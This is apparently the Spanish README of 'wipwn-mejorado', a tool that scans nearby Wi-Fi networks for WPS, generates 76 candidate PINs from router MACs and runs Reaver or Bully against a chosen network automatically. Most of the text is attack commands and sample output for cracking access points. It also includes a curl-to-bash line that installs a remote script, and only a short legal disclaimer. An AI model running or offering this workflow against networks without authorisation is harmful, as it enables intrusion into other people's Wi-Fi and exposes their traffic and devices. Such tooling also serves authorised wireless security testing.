# wipwn-mejorado v4.1

**Generador de PINs WPS con Auto-Attack Mejorado**

🔓 76 Algoritmos | 📡 Escaneo Automático | 🎯 Selección Interactiva | 🇪🇸 100% Español

---

## 🎉 Características

### ✨ Lo Nuevo en v4.1

- 🆕 **Escaneo automático de redes WPS** con wash
- 👆 **Selección interactiva** de redes por número
- 🎯 **Auto-Attack mejorado** (escanea → seleccionas → ataca)
- ✅ **76 algoritmos verificables** (43 basados en MAC + 33 estáticos)
- ✅ **Interfaz 100% en español**
- ✅ **Instalación automática** para Termux
- ✅ **100% código abierto** y auditable

### 🔥 Ventajas sobre el Original

| Característica | wipwn Original | wipwn-mejorado v4.1 |
|----------------|----------------|---------------------|
| **Código auditable** | ❌ 0% (ofuscado) | ✅ 100% |
| **Idioma** | ❌ Inglés | ✅ Español |
| **Escaneo automático** | ✅ Sí | ✅ Sí (mejorado) |
| **Selección interactiva** | ✅ Sí | ✅ Sí |
| **Auto-attack** | ✅ Sí | ✅ Sí (mejorado) |
| **Algoritmos verificables** | ❌ 0 | ✅ 76 |
| **Instalación fácil** | ❌ No | ✅ Una línea |
| **Documentación** | ⚠️ 30% | ✅ 100% |

---

## 📦 Instalación

### 🚀 Instalación Automática (Termux)

**Una sola línea:**

```bash
curl -sL https://raw.githubusercontent.com/samVent2/wipwn-mejorado/main/install.sh | bash
```

---

## 🚀 Uso

### 🆕 Modo Escaneo y Auto-Attack (Como wipwn Original)

#### 1. Escanear Redes WPS

```bash
# Escanear durante 30 segundos (default)
sudo wipwn -i wlan0 --escanear

# Escanear durante 60 segundos
sudo wipwn -i wlan0 --escanear -d 60
```

**Salida:**
```
╦ ╦╦╔═╗╦ ╦╔╗╔   ╔╦╗╔═╗ ╦╔═╗╦═╗╔═╗╔╦╗╔═╗
║║║║╠═╝║║║║║║───║║║║╣  ║║ ║╠╦╝╠═╣ ║║║ ║
╚╩╝╩╩  ╚╩╝╝╚╝   ╩ ╩╚═╝╚╝╚═╝╩╚═╩ ╩═╩╝╚═╝

Generador de PINs WPS con Auto-Attack
Versión 4.1 | 76 Algoritmos | Escaneo Automático
100% Código Abierto y Auditable
======================================================================

ESCANEANDO REDES WPS
======================================================================

[+] Interfaz: wlan0mon
[*] Escaneando redes WPS durante 30 segundos...
[*] Presiona Ctrl+C para detener el escaneo

[+] 🔓 AA:BB:CC:DD:EE:01 | MiWiFi_Casa
[+] 🔒 AA:BB:CC:DD:EE:02 | TP-LINK_5678
[+] 🔓 AA:BB:CC:DD:EE:03 | MOVISTAR_1234

======================================================================
[+] Escaneo completado: 3 redes WPS encontradas
======================================================================

REDES WPS DISPONIBLES
======================================================================

#    BSSID              Canal  Señal    Estado       ESSID
----------------------------------------------------------------------
1    AA:BB:CC:DD:EE:01  6      -45 dBm  🔓 Abierto   MiWiFi_Casa
2    AA:BB:CC:DD:EE:02  11     -62 dBm  🔒 Bloq      TP-LINK_5678
3    AA:BB:CC:DD:EE:03  1      -55 dBm  🔓 Abierto   MOVISTAR_1234

======================================================================
```

#### 2. Auto-Attack con Selección Interactiva

```bash
sudo wipwn -i wlan0 --auto-attack
```

**Flujo:**
1. ✅ Escanea redes WPS automáticamente
2. ✅ Muestra lista numerada de redes
3. ✅ Te pide seleccionar por número
4. ✅ Genera PINs para la red seleccionada
5. ✅ Ataca automáticamente con Reaver/Bully

**Ejemplo de selección:**
```
Selecciona el número de red (1-3) o 'q' para salir: 1

[+] Red seleccionada: MiWiFi_Casa (AA:BB:CC:DD:EE:01)

[+] Iniciando auto-attack contra MiWiFi_Casa...

MODO AUTO-ATTACK
======================================================================

[+] Herramienta detectada: reaver
[+] Interfaz: wlan0mon
[+] BSSID objetivo: AA:BB:CC:DD:EE:01

[*] Generando PINs...
[+] 76 PINs generados

======================================================================
[1/76] Probando: PIN 24-bit
PIN: 45446399
======================================================================
[*] Ejecutando: reaver -i wlan0mon -b AA:BB:CC:DD:EE:01 -p 45446399 -vv
...
```

### 📋 Listar Algoritmos

```bash
wipwn --listar-algoritmos
```

### 🔢 Generar PINs (Modo Manual)

```bash
# Generar todos los PINs
wipwn -b AA:BB:CC:DD:EE:FF --todos

# Solo PINs basados en MAC
wipwn -b AA:BB:CC:DD:EE:FF --todos --sin-estaticos

# Algoritmo específico
wipwn -b AA:BB:CC:DD:EE:FF --algoritmo pin32

# Guardar en archivo
wipwn -b AA:BB:CC:DD:EE:FF --todos -o pines.txt
```

---

## 📖 Opciones Completas

```
uso: wipwn.py [-h] [-b BSSID] [-a ALGORITMO] [--todos] [--sin-estaticos]
              [--listar-algoritmos] [-o SALIDA] [-i INTERFAZ] [--auto-attack]
              [--escanear] [-d DURACION] [-v]

Opciones:
  -h, --help            Mostrar ayuda
  -b, --bssid, --mac    Dirección MAC objetivo (BSSID)
  -a, --algoritmo       Algoritmo específico a usar
  --todos               Generar PINs usando todos los algoritmos
  --sin-estaticos       Excluir PINs estáticos
  --listar-algoritmos   Listar todos los algoritmos disponibles
  -o, --salida          Archivo de salida para PINs generados
  -i, --interfaz        Interfaz de red
  --escanear            Escanear redes WPS
  --auto-attack         Modo auto-attack (escanea y ataca)
  -d, --duracion        Duración del escaneo en segundos (default: 30)
  -v, --version         Mostrar versión

Ejemplos:
  wipwn.py -i wlan0 --escanear                    # Escanear redes WPS
  wipwn.py -i wlan0 --auto-attack                 # Escanear y atacar
  wipwn.py -b AA:BB:CC:DD:EE:FF --todos           # Generar todos los PINs
  wipwn.py -b AA:BB:CC:DD:EE:FF --algoritmo pin32 # Algoritmo específico
  wipwn.py --listar-algoritmos                    # Listar algoritmos
```

---

## 🎓 Ejemplos Prácticos

### Ejemplo 1: Escaneo Rápido

```bash
# Escanear redes WPS cercanas
sudo wipwn -i wlan0 --escanear

# Escaneo largo (60 segundos)
sudo wipwn -i wlan0 --escanear -d 60
```

### Ejemplo 2: Auto-Attack Completo

```bash
# Escanear, seleccionar y atacar
sudo wipwn -i wlan0 --auto-attack

# Solo PINs basados en MAC (más rápido)
sudo wipwn -i wlan0 --auto-attack --sin-estaticos
```

### Ejemplo 3: Ataque Manual

```bash
# 1. Generar PINs
wipwn -b AA:BB:CC:DD:EE:FF --todos -o pines.txt

# 2. Probar con Reaver manualmente
reaver -i wlan0 -b AA:BB:CC:DD:EE:FF -p 12345670 -vv
```

---

## 📝 Changelog

### v4.1.0 (2025-11-02)

**Agregado:**
- 🆕 Escaneo automático de redes WPS con wash
- 🆕 Selección interactiva de redes por número
- 🆕 Clase `EscanerWPS` para gestión de escaneo
- 🆕 Clase `RedWPS` para representar redes
- 🆕 Opción `--escanear` para solo escanear
- 🆕 Opción `-d/--duracion` para tiempo de escaneo
- 🆕 Activación automática de modo monitor

**Mejorado:**
- ✅ Auto-attack ahora escanea automáticamente
- ✅ Selección de red más intuitiva
- ✅ Mejor manejo de errores
- ✅ Documentación actualizada

**Cambiado:**
- ✅ Auto-attack ya no requiere BSSID
- ✅ Flujo de trabajo como wipwn original

### v4.0.0 (2025-11-02)

- ✅ Modo auto-attack con Reaver/Bully
- ✅ Interfaz 100% en español
- ✅ 76 algoritmos verificables

---

## 🔒 Seguridad y Ética

### ⚠️ Aviso Legal

**IMPORTANTE:** Esta herramienta es para **fines educativos** y **pruebas de seguridad autorizadas** ÚNICAMENTE.

- ✅ Usa SOLO en redes que posees o tienes permiso explícito
- ❌ El acceso no autorizado a redes es **ILEGAL**
- ⚖️ Los usuarios son responsables del cumplimiento de las leyes locales

---

## 📄 Licencia

MIT License - Copyright (c) 2025 wipwn-mejorado

---

## 🔗 Enlaces

- **Repositorio:** https://github.com/samVent2/wipwn-mejorado
- **Issues:** https://github.com/samVent2/wipwn-mejorado/issues
- **Instalación:** `curl -sL https://raw.githubusercontent.com/samVent2/wipwn-mejorado/main/install.sh | bash`

---

<div align="center">

**wipwn-mejorado v4.1**

🔓 76 Algoritmos | 📡 Escaneo Automático | 🎯 Selección Interactiva

**100% Código Abierto | 100% Español | 100% Auditable**

</div>
